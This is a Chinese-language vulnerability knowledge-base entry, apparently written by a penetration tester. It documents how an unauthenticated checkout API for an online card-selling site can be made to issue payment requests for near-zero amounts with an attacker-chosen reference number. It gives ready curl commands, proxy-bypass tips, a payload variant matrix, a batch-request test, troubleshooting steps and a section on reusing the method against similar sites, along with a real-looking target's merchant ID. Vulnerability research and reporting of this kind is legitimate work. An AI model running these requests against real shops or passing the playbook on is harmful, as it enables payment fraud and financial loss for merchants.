# 支付结账接口金额篡改（POST /api/payments/checkout）

> 更正关系：同端点的未授权建单面见 kb#50347（category=unauthorized，high），那条当时判定「total 由服务端固定、未证明可控」。
> 本条用同一接口实测推翻该边界：**total 与 refno 都是请求方可控字段**，故资金面升级为 Critical。两条互补，不重复。

## 适用面 / 指纹
自研 Next.js（Vercel 或 Cloudflare 前置）卡站 / 代充 / 电商，支付域以 `/api/payments/*` 暴露：
- `POST /api/payments/checkout` —— 返回第三方收单网关的**完整支付表单字段**（不是跳转 token）
- `POST /api/payments/promptpay` —— 同形兄弟接口
- `GET  /api/payments/status?refno=...` —— 状态查询（真实 refno 与随机 refno 不可区分，不构成枚举）

最硬指纹：响应结构为
```json
{"refno":"...","url":"https://payments.<psp>/payment","fields":{"merchantid":"...","refno":"...","customeremail":"...","productdetail":"...","total":"1000.00","lang":"EN","cc":"00"}}
```
`fields` 是**直接要 POST 给 PSP 的表单体**，一旦服务端在这里拼了客户端可控的 `total`，就是金额篡改。

## 前置条件
- 零账号 / 零 Cookie / 零 Token / 零 CSRF；只要一个格式合法的邮箱（无需可收信）。
- 必须直连：`curl --noproxy '*'`，或 `--resolve <host>:443:<anycast-ip>` 直连源站；本机有 TUN/系统代理时走代理易拿到假 200 / 假 400。
- 串行即可；该端点无限速，但取证只需 5~6 发。

## 复现步骤

### 0) 确认活路由且只收 POST
```bash
H='https://<target>'
curl -sS --noproxy '*' -X OPTIONS "$H/api/payments/checkout" -D - -o /dev/null
# HTTP/2 200 / allow: POST / content-length: 4
```

### 1) 基线：拿服务端的"官方价"
```bash
curl -sS --noproxy '*' -X POST "$H/api/payments/checkout" \
  -H 'Content-Type: application/json' \
  -d '{"email":"probe@example.com"}' -w '\n[%{http_code} %{size_download}B]\n'
```
```json
200 / 254B
{"refno":"076669556429","url":"https://payments.paysolutions.asia/payment",
 "fields":{"merchantid":"88754417","refno":"076669556429","customeremail":"probe@example.com",
           "productdetail":"WORPT Visa Card","total":"1000.00","lang":"EN","cc":"00"}}
```
记下 baseline `total`（本目标 1000.00）与 `refno` 长度（12 位数字）。

### 2) 主判据：只改 total，看服务端是否跟随
```bash
-d '{"email":"probe@example.com","total":0.01}'    # → 200 fields.total="0.01"
-d '{"email":"probe@example.com","total":0.001}'   # → 200 fields.total="0.00"   ← 取整到分，归零
```
**判据：响应 `fields.total` 逐字节等于（或按两位小数取整后等于）请求值。** 这是服务端自己拼报文时采信了客户端输入，不是回显。

### 3) 变体矩阵（一次跑完，用于定性强度）
| 请求体 | 结果 | 含义 |
|---|---|---|
| `{"total":1,"total":999999}` | `fields.total="999999.00"` | JSON 重复键后者覆盖，**无上限** |
| `{"total":"99999999999999.99"}` | `fields.total="99999999999999.98"` | 字符串入参同样采信，浮点精度截断 |
| `{"total":0}` / `-100` / `"abc"` / `"Infinity"` / 对象 / 数组 | `400 {"error":"Invalid amount."}` | **只有一层** `total>0` 校验，无上界 |
| `{"refno":"HACKREF001"}` | 顶层与 `fields.refno` 均 = `HACKREF001` | refno 客户端可指定（同 refno 重复提交均 200） |

### 4) 排除"整包透传"假象（这步决定定性）
把 `merchantid` / `productdetail` / `currency` / `cc` / `payee` / `address` / `callback` / `returnUrl` / `notify_url` / `orderNo` / `amount` / `price` / `quantity` 一并塞进请求体 → **全部被忽略，响应仍是原值**。
说明 handler 是**显式读取 total 与 refno 两个字段**并拼报文，不是把客户端 JSON 整体转发；因此这两个字段确实被消费，篡改必然进入签发给 PSP 的报文。

### 5) 限速面
15 并发 `total=0.01` → 0.42s 内 15×200、0×429。可批量出低价支付链接。

## 危害定性与边界（如实）
- **成立**：任何未认证请求方都能为标价 1000 THB 的商品生成 `total=0.00~0.01` 的支付请求报文，`refno` 任指；报文无签名字段、无服务端价格绑定，客户端可直接原样 POST 给 PSP 的 `/payment`。构成**支付金额篡改 / 零成本下单**（资金面 Critical）。附带：`refno` 可控 ⇒ 可与站内其它按 refno 关联的逻辑互相打（订单归属混淆、重放）。
- **未证明**：未向第三方 PSP 实际提交支付表单，**网关侧是否按篡改金额受理/扣款/发货未验证**（第三方不在授权范围）。所以对外报告措辞应为「服务端签发可用的篡改金额支付请求」，而不是「已零元拿到卡」。若要闭链，需在授权范围内用自有测试账号完成一笔 0.01 支付并观察发卡回执。

## 常见失败原因 / 排除法
| 现象 | 处理 |
|---|---|
| 200 但 body 是 HTML / 前端页面 | 打到 SPA catch-all；加 `Accept: application/json` 或换直连源站 |
| 全部 4xx / 挑战页 | 平台代理污染，`--noproxy '*'` 直连；必要时 `--resolve` 到 anycast |
| `fields.total` 恒等于 baseline，改 total 无反应 | 该站做了商品价绑定（正常实现），本条不成立，去找 SKU/券/数量维度 |
| 返回 `401` / `Not authenticated.` | 鉴权门存在，改去打 sibling 路由（`/promptpay`、`/status`、回调） |
| `total` 有效但 `-100` 也 200 | 用了无符号/绝对值处理，先确认能不能压到 0.00（亚分取整往往更稳） |
| refno 传入被忽略但 total 生效 | 只有 total 单体缺陷，仍按金额篡改定级 |

## 同类复用提示
自研卡站/代充站普遍在 `/api/{payments,orders,checkout}` 自拼 PSP 报文体。换目标时只改 `H` 与路径，判据不变：
1. 响应里有没有 `fields`（= 直接可提交的 PSP 表单）；
2. 只改 `total` 一发，看 `fields.total` 是否跟随；
3. 再塞一遍 merchantid/回调看是否被忽略，用来区分「显式读字段」与「整包透传」。